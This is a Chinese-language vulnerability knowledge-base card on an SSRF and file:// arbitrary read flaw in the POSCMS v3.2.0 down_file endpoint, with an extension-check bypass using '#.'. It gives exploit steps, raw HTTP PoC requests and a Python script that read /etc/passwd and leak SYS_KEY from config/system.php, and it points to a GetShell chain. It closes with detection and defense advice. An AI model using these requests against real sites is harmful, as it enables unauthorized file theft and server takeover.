---
id: web-generic-ssrf-poscms-downfile-dr-catcher-data-file-protocol-extension-bypass
title: 'POSCMS down_file 的 file 参数经 dr_catcher_data 无协议限制 SSRF：file:// 读本地文件；URL 末尾加 #. 让 strrchr 取到空扩展名，绕过 .php 拦截读 config/system.php 泄 SYS_KEY'
type: scenario
domain: web
path: web/generic/ssrf
technique: poscms-downfile-unrestricted-url-file-protocol-strrchr-extension-bypass
tags:
- ssrf
- lfi
- file-read
- php
- file-protocol
- extension-bypass
- strrchr
- poscms
- codeigniter
- upload
- cms
- dr-authcode
affected_versions: POSCMS v3.2.0（2018.11.27）
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:32:54+08:00'
  notes: 已对照原文源码、文字与 23 张图核对：down_file 源码 Part0–6 顺序、dr_catcher_data 无协议限制、strrchr 扩展名白名单、file=/etc/passwd 与 file:///var/www/html/POSCMS/config/system.php#. 的响应及 uploadfile/201904/ 文件名（0c2ef7b870.、751addc583.）均与原文/截图一致；affected_versions 复核：原文标题与软件版本明确为 POSCMS v3.2.0（2018.11.27，config 截图 DR_VERSION 3.2.0），保留该版本；PHP 5.5.38/MySQL 5.5.60/Apache 2.4.6 为环境未入版本字段；dedup 判 new；未复跑。
url: /docs/web/generic/ssrf/web-generic-ssrf-poscms-downfile-dr-catcher-data-file-protocol-extension-bypass/
draft: false
kb_aliases:
- POSCMS SSRF
- down_file SSRF
- dr_catcher_data SSRF
- file:// 任意文件读取
- '#. 扩展名绕过'
- strrchr 扩展名检查绕过
- 上传接口 file 参数
- .php 过滤绕过
---

## 一句话结论

POSCMS v3.2.0 会员接口 `POST /index.php?s=member&c=api&m=down_file&ajax=1` 收两个 POST 字段：`url`（形如 `code=<密文>` 的参数串）与 `file`（远程 URL）；`file` 交给 `dr_catcher_data()` 用 `file_get_contents()`/curl 抓取且不限协议，`file=file:///etc/passwd` 即可把任意本地文件取回并落到 Web 可访问的 `uploadfile/年月/<随机名>.<ext>`。保存前只从 URL 用 `strrchr($furl,'.')` 取扩展名并要求在 `$exts` 白名单内且不等于 `php`——在 URL 末尾加 `#.`（或 `?.`）让最后一个 `.` 之后为空，`$fileext` 算成空串通过检查，而 PHP 的 `file://` 仍打开原来的 `config/system.php`，把 PHP 源码存成无扩展名文件直接读，泄漏含 `SYS_KEY` 的系统配置。

## 原理

- **入口与参数**：`diy/module/member/controllers/Api.php::down_file()`，会员模块接口 `index.php?s=member&c=api&m=down_file`（原文在 `stats.js` 里全局搜到调用）。`$url = explode('&', $this->input->post('url')); foreach ... $p[$item[0]] = $item[1];` 把 POST `url` 字段当类查询串解析（如 `code=<...>`）；`$furl = $this->input->post('file')`。
- **权限门槛**：`!$this->uid` 拒绝游客；会员组 `is_upload` 权限 + 附件空间判断。注册一个普通会员即可。
- **`code` 决定白名单与目录**：`list($size, $ext, $path) = explode('|', dr_authcode($p['code'], 'DECODE'));`：`$ext` 逗号分隔放行扩展名（`$exts = explode(',', $ext)`）；`$path` 为 `0`/空（falsy）时走默认 `SYS_UPLOAD_PATH.'/'.date('Ym')` → `uploadfile/年月/`；`$size` 参与会员附件空间比较。不带 `code` 时 `$ext` 为空 → `$exts` 变成 `['']`（只放行无扩展名）。
- **`dr_catcher_data()` 无协议限制**（`diy/dayrui/helpers/function_helper.php`）：`allow_url_fopen` 开就走 `@file_get_contents($url)`，否则 `curl_init($url)`+`curl_exec`，没有任何协议/地址校验 → `file://` 本地读、`http://` SSRF 都行。
- **扩展名过滤顺序**：先抓取（Part4 `$file = dr_catcher_data($furl)`），后过滤（Part5）：`$fileext = strtolower(trim(substr(strrchr($furl, '.'), 1, 10)));` 再 `!in_array($fileext, $exts)` 拒、`$fileext == 'php'` 拒。
- **`#.` 绕过**：`strrchr($furl,'.')` 返回最后一个 `.` 起的内容。给 `file:///…/config/system.php` 末尾加上 `#.` 后，最后一个 `.` 是刚加的那个点，`strrchr` 返回 `"."`，`substr(".",1,10)` 得 `""` → `$fileext=''` → 满足 `in_array('', [''])` 且 `'' != 'php'`；而 PHP 的 `file://` URL 解析把 `#` 之后当片段、`?` 之后当查询串，实际打开仍是 `system.php`（原文 `#.` 与 `?.` 都提到）。
- **落盘与回显**：`$filename = substr(md5(time()), 0, 7).rand(100, 999);` 再 `file_put_contents($path.$filename.'.'.$fileext, $file)`，`attachment_model->upload()` 入库后返回 JSON `{status:1,id,name}`。`$fileext=''` 时文件名形如 `0c2ef7b870.`（尾点），Apache 不按 PHP 解析 → 浏览器直接看到源码。
- **无 `code` 也能过**：`explode(',', null)` 得 `['']`，正好包含空扩展名；`file=/etc/passwd` 无 `.`（`strrchr` 返回 false → 空）也能落盘并被读到。

## 触发条件

- POSCMS v3.2.0（2018.11.27 版）且会员接口 `down_file` 可达；注册登录普通会员满足 `uid` 与上传权限。
- 服务器 `allow_url_fopen` 开启或 curl 扩展可用（`dr_catcher_data` 任一分支），PHP `file://` wrapper 可用（默认）。
- 目标文件对 PHP 进程可读（`/etc/passwd`、`config/system.php` 等）。
- 落盘目录 `uploadfile/` 可写且 Web 可访问（用于查看读到的内容）。

## 利用步骤

1. 前台注册/登录普通会员（带会员 cookie）。
2. 找调用点：全局搜 `down_file` → `dayrui/static/js/stats.js` 里 `/index.php?s=member&c=api&m=down_file`；Burp 里加 `ajax=1`。
3. 读普通文件：`POST /index.php?s=member&c=api&m=down_file&ajax=1`，body `file=/etc/passwd`（不带 `url`/`code`）→ 响应 `{"status":1,"id":12,"name":"0c2ef7b870."}` → 访问 `http://target/uploadfile/201904/0c2ef7b870.` 看到 `/etc/passwd` 内容。
4. 读 PHP 源码被拦：`file=./config/system.php` → `{"status":0,"code":"远程文件扩展名（php）不允许","id":0}`。改成 `file=file:///var/www/html/POSCMS/config/system.php#.` → `{"status":1,"id":13,"name":"751addc583."}` → 访问 `http://target/uploadfile/201904/751addc583.` 得到 `config/system.php` 源码（含 `SYS_KEY` 等）。
5. 拿到 `SYS_KEY` 后伪造 `code` 放行 `html` 扩展名并上传恶意 html，续 GetShell 链（见关联卡）。

## PoC

```http
POST /index.php?s=member&c=api&m=down_file&ajax=1 HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <会员登录 cookie>

file=/etc/passwd
```

```http
POST /index.php?s=member&c=api&m=down_file&ajax=1 HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <会员登录 cookie>

file=file:///var/www/html/POSCMS/config/system.php#.
```

```python
import requests
s = requests.Session()
# ... 先以普通会员登录并带上 cookie ...
r = s.post('http://target/index.php?s=member&c=api&m=down_file&ajax=1',
           data={'file': 'file:///var/www/html/POSCMS/config/system.php#.'})
j = r.json(); print(j)                    # {"status":1,"id":13,"name":"751addc583."}
src = s.get('http://target/uploadfile/201904/' + j['name']).text
print(src[:500])                          # config/system.php 源码（含 SYS_KEY）
```

注：PoC 按原文 Burp 请求整理（`/var/www/html/POSCMS/`、日期目录 `201904`、文件名均为原文环境取值）；未在本机复跑。

## 变体与关联

- GetShell 续链：[[web-php-rce-poscms-downfile-dr-authcode-forge-html-upload-addhandler-getshell]]（用本卡泄漏的 `SYS_KEY` 伪造 `code` 放行 html → 上传含 PHP 的 html → Apache AddHandler .html 执行）。
- 同类 file:// 任意读/无限制抓取：[[web-generic-ssrf-php-curl-get-file-scheme-config-read]]（DOYO CMS `curl_get` 的 y 参数）、[[web-generic-ssrf-php-compress-zlib-data-wrapper-userinfo-host-bypass]]、[[web-php-copy-source-file-scheme-arbitrary-read]]、[[web-php-moviecms-like-play-base64-file-get-contents-arbitrary-read]]。
- 变体：末尾加 `?.`（query 被忽略）/`#.`（fragment 被忽略）；不带 `code` 时只能放行空扩展名，带泄露的 `SYS_KEY` 可自制 `code` 放行任意白名单（如 `html,`）；仅 `http://` 利用则成普通 SSRF 打内网；结合 `php://filter`（若未被 ext 判断影响）。
- 边界：`allow_url_fopen=0` 且无 curl → `dr_catcher_data` 返回 null；`open_basedir` 挡住目标路径；落盘目录不可写或不可 Web 访问；`url` 的 `code` 被服务端校验（密钥未知时只能空扩展名）；目标为 PHP 7+ 也不再放行 `php` 扩展名本身。

## 检测与防御

- 检测：`file=` 参数出现 `file://`、`http://`、`data://`、`php://`、`#`、`?`；`uploadfile/` 下出现无扩展名/尾点文件名或 html；会员接口触发服务器对外连接（SSRF 出站流量）；`down_file` 被大量调用。
- 防御：`dr_catcher_data` 按白名单限制协议（仅 http/https）并封禁内网地址；扩展名判断前先 `parse_url()` 取纯 path，拒绝以 `#`/`?` 影响取扩展名的输入；不要把扩展名白名单交给客户端可伪造的加密串（改由服务端权限/配置决定）；强制重命名并固定安全扩展名；上传目录禁脚本执行（Apache `php_flag engine off`/`RemoveHandler`）；`SYS_KEY` 保密并在泄漏后轮换；升级修复版。
